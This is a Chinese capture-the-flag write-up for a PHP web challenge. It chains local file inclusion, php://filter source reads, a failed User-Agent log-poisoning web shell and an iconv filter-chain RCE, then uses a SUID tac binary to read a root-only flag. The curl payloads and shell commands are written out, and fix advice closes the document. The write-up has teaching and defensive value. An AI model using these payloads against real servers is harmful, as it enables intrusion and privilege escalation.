---
title: "【解题思路】stage 2 - 文档管理系统（P8851 · Web · ZeroG 2026 秋季新神赛）"
category: web
source_run: ctfplus-archive
date: 2026-11-25
tags: ["P8851"]
---

## 题目特征

- ctfplus 题库 P8851（web）；本篇来自赛后 writeup，flag 值已隐藏。

ctfplus 动态容器题：首页是单文件（CSS/JS 全内联）的「碰星文件管理」，可注入点是 `file` 参数。整条链：LFI → 流封装绕过 → filter 链 RCE → SUID 读 flag；两个坑分别是 `file_exists()` 造成的「空响应 = 存在」oracle，和被日志投毒写坏的 PHP 无法再 include。

## 关键步骤

### 1. 容器与入口
```
POST /api/challenge/start   {"problemId":"2120209483127853056","vpnCount":0}
→ {"containerInfos":[{"addresses":["80-<uuid>.challenge.ctfplus.cn"],"restTime":…}]}
```

拿到 `http://80-<uuid>.challenge.ctfplus.cn/`，`Server: Apache/2.4.54 (Debian)`，首页 `<title>碰星文件管理</title>`。

首页是**单文件**：84,939 字符，CSS/JS 全内联，无外链。翻 JS 只找到一处真实网络调用：

```js
fetch('index.php?file=' + encodeURIComponent(name), {method: 'GET'})
```

即「文档在线预览」直接调用 `index.php?file=`。其余「上传 / 评论 / 回复」全是纯前端演示（`toast('已打开回复框（演示）')`），没有上传接口 —— **攻击面只有 `file` 一个参数**。

### 2. 代码审计：`file` 既做流封装又做 include
用 `php://filter` 把 `index.php` 源码读回来（2,797 B），核心就三块：

```php
$file = isset($_GET['file']) ? $_GET['file'] : 'welcome.txt';
$file = str_replace('../', '', $file);
$file = str_replace('..',   '', $file);

$is_stream = preg_match('#^[a-zA-Z0-9._+-]+://#', $file) === 1;
if ($is_stream)            { $target = $file; }
elseif (file_exists($file))       { $target = $file; }
elseif (file_exists('files/'.$file)) { $target = 'files/'.$file; }

if ($target === null) { echo "未找到指定的文档，请确认文件名称是否正确。\n"; exit; }
include($target);
```

三个关键点：

1. **`xxx://` 前缀直接进 `include`** —— 任何 PHP 流封装都能用；
2. 非 stream 时 `file_exists()` + **失败才 `files/` 前缀**，构成一个天然的存在性 oracle：
   - 响应**空** ⇒ include 成功（文件存在 / 是目录 / 无权限读）
   - 响应 `未找到指定的文档` ⇒ 不存在
3. `str_replace('..')` 挡的是 `../`，但对**绝对路径**和**流**毫无作用。

顺带记下「安全策略」：

```php
$WAF_PATTERN = '/(flag|cat|ls|\*|\?)/i';
if (isset($_GET['cmd'])) { if (preg_match($WAF_PATTERN, $cmd)) { ... exit; } }
function run_maintenance_command($command) { return system($command); }   // 定义了，但全文没调用过
```

`cmd` 被校验却不被使用、`system()` 包好的函数没人调 —— 典型的「作者留了后门但没接线」，也提示了题面那句「不暴露自己的前提下」：**别去碰 `cmd`，绕开它**。

### 3. 任意文件读（第一步成果）
```bash
# 源码
curl -G 'http://T/index.php' --data-urlencode 'file=php://filter/convert.base64-encode/resource=index.php'
# 系统文件
curl -G 'http://T/index.php' --data-urlencode 'file=php://filter/convert.base64-encode/resource=/etc/passwd'
```

`/etc/hostname` = `dep-<uuid>-<pod>` ⇒ K8s pod；`/etc/apache2/sites-enabled/000-default.conf` ⇒ `DocumentRoot /var/www/html`。

`/flag` 用直接 include 探测是**空响应**、`/flag.txt`、`/root/flag` 全是 `未找到` ⇒ `/flag` 存在，但 `www-data` 读不出来（后面证实是 `400 root:root`）。

### 4. 从 LFI 到 RCE：三条路，两条死
`allow_url_include=Off`，`data://`、`php://input` 直接 include 都是空输出，先排除「一行马」。

**日志投毒（失败，但踩坑值得记）**

`/var/log/nginx/access.log` 可读可写（UA 会被原样记录）。第一次投：

```bash
curl -A '<?php system($_GET["c"]); ?>' 'http://T/index.php?file=welcome.txt'
curl -G 'http://T/index.php' --data-urlencode 'file=/var/log/nginx/access.log' --data-urlencode 'c=id'
→ HTTP 500, Content-Length: 0
```

日志里落成 `"<?php system($_GET[\"c\"]); ?>"` —— **`\"` 在 PHP 字符串外是非法 token**，include 整个日志在编译期就 parse error，一行输出都出不来。改单引号重投也没用：坏行还在文件里，`<?php` 出现 2 次，依旧 500。

> 结论：日志投毒对「已经被自己写脏」的日志是**不可逆**的；要么换一个干净的日志，要么别走这条路。Apache 的 `/var/log/apache2/{access,error}.log` 在这个 vhost 下是空的，换不过去。

**php://filter iconv 链（成功）**

`php://filter` 属于本地封装，不受 `allow_url_include` 限制。用 [synacktiv/php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) 生成一条 iconv 链，把 `<?php system($_GET[0]);?>` 用 `convert.base64-decode` 还原进 include：

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]);?>'
# 5110 字节的 php://filter/convert.iconv.*|convert.base64-decode/resource=php://temp

curl -G 'http://T/index.php' --data-urlencode "file=$CHAIN" --data-urlencode '0=id'
→ uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

（链尾会刷一堆 iconv 残渣字节，取命令输出时截到第一个 `\xef\xbf\xbd` 即可。）

### 5. 读 flag：`/flag` 是 400 root，但 `tac` 是 SUID
```
-r-------- 1 root root 48 /flag          # www-data 直接 head 就是 Permission denied
-rwsr-xr-x 1 root root   /usr/bin/tac    # 而它 setuid root
```

镜像里 `find / -perm -4000` 除了 `su/mount/umount/passwd/...`，还多了一个 **`/usr/bin/tac`**（GNU coreutils 的「倒序 cat」，正常发行版不会给 SUID）。它以 root 打开文件，单行文件倒序还是原样：

```bash
/usr/bin/tac /flag
→ ZeroGFlag{<FLAG>}
```

### 6. 完整 kill chain
```
起容器 → 首页找到唯一入口 index.php?file=
       → php://filter 读源码 → 确认 include 任意流/绝对路径（LFI）
       → allow_url_include=Off，日志投毒被脏行 parse error 废掉
       → php://filter iconv 链 → RCE (www-data)
       → /flag 400 root，SUID /usr/bin/tac 读走
       → submit ZeroGFlag{...}
```

### 8. 修复建议
1. `include` 只允许白名单文件名，路径与文件名都做 `basename()` + 正则白名单，禁止任何 `://`；
2. `allow_url_include=Off`（已是）之外，把 `php://filter`/`php://input` 一律挡掉（`stream_wrapper_unregister` 或白名单）；
3. `/flag` 用 400 之外，镜像里**清掉多余的 SUID**（`/usr/bin/tac` 这种）；
4. `cmd`/`run_maintenance_command` 这类死代码直接删除 —— 它不会被执行，但会误导审计与给出攻击联想。

### 9. 小结
这题的分层很干净：**LFI（file 参数）→ 流封装绕过 → filter 链 RCE → SUID 读 flag**。两个坑值得记：`file_exists()` 分支造成的「空响应 = 存在」oracle；以及日志投毒一旦写进非法 token，整个日志文件就永久不可 include（compile 阶段就死，`display_errors=0` 只给你一个 500）。

## 可复用命令

### 7. 复现
```bash
cd <HOME>/ctf/ctfplus/8851
python3 solve.py                 # 自动复用/起容器，跑到打印 flag
python3 solve.py --host <域名>   # 复用已有实例
python3 tools/ctfplus.py submit 8851 'ZeroGFlag{...}'
```

[[method/web/Web-从信号到入口]]
